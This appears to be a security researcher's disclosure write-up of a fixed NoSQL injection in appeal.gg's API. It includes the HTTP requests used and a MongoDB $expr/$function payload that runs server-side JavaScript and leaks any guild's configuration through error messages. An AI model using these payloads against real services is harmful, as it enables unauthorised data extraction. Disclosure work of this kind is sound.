<!-- P2 -->
## You banned me? welp, I will dump your data!
*Fixed on: 08/04/2026*

[Website](https://appeal.gg) | [Discord](https://sapph.xyz/server)

appeal.gg is a platform made by the dev of Sapphire to basically handle appeal forms. The dashboard looks nice:

![dashboard](assets/appeal1.png)

Inspecting requests sent to the dashboard API, I saw that if you put an object instead of an identifier, it will throw an error, but if I put something like `{"$neq": 1}`, the request now says that everything is good (and the change is made)... something already smelling bad there.

```http - Request inspector
PATCH /api/v1/user-guilds/$guildId/sections/forms HTTP/1.1
Content-Type: application/json
Host: dashboard.appeal.gg

{
    "shortDescription":"test",
    "_metadata":{
        "formId":{
            "$neq": 1
        }
    }
}

# Returns a 200 OK
```

But, it seems that on the dashboard I was constrained to only the document of my guilds. So, I started to think on places where I could be in the context of another document where I could have some permissions... and that was the same appeal page of the guild at `https://appeal.gg/{invite.code}`!

![NTTS appeal page](assets/appeal2.png)

When sending the answers for a specific form, this request is sent:

```http - Request inspector
POST /api/v1/guilds/$guildId/submissions HTTP/1.1
Content-Type: application/json
Host: appeal.gg

{
    "formId":"<Integer>",
    "answers":{
        "$questionId":"<String>"
    },
    "encr":false
}
```

I first put something strange on `formId` like `{"$abc":123}`, and the server said:

```json
{
    "code":8,
    "message":"Internal error: Executor error during find command: unknown operator: $abc"
}
```

So, I get error messages and I'm injecting NoSQL operators, good. Now, watching the MongoDB docs, I saw the [$expr](https://www.mongodb.com/docs/manual/reference/operator/query/expr/) predicate operator:

> Syntax: `{ $expr: { <expression> } }`
>
> The argument can be any valid expression.

On this operator, you could put anything that is a valid expression, like this:

```json
{
    "$expr": { 
        "$gt": [ "$tomatoes.viewer.rating", "$tomatoes.critic.rating" ] 
    } 
}
```

And there is the expression operator `$function`, which has this syntax:

```json
{
  $function: {
    body: <code>,
    args: <array expression>,
    lang: "js"
  } 
}
```

This basically lets you run arbitrary JavaScript (on the DB) against the document. Note that this will only work if the MongoDB instance has JavaScript enabled... and in this case it was enabled.

So, by putting this:

```json payload.json
{
    "formId":{
        "$expr":{
            "$function":{
                "body":"function t(){ return true; }",
                "args":[],
                "lang":"js"
            }
        }
    },
    "answers":{
        "$questionId":"<String>"
    },
    "encr":false
}
```

The server would now say that everything is okay, but it can't find the form (probably because with that, the server does not know what form to refer to), but knowing that the server shows errors, I tried changing the `body` to:

```js
function t(){
    throw Error("owo");
}
```

and the server said:

```json
{
    "code":8,
    "message":"Internal error: Executor error during find command: appealgg.**** :: caused by Error: owo"
}
```

We can also see data, and on MongoDB there is a special variable called `$$ROOT` and it refers to the current document. So by putting it in the args, adding an argument to the function and changing its code to show the argument in the error:

![Pwned](assets/appeal3.png)

> Note: That data is from my own server

Yes, I can extract the entire configuration document from any server with this. Chained with the [Sapphire bug](/path_cancel/sapphire.md) could allow you to read appeals sent by other users as it leaks the channel where appeals are submitted (since you can configure this bot to integrate with Sapphire). Note that you don't need to be able to submit appeals to exploit this.

The dev fixed it some hours after I reported the bug.
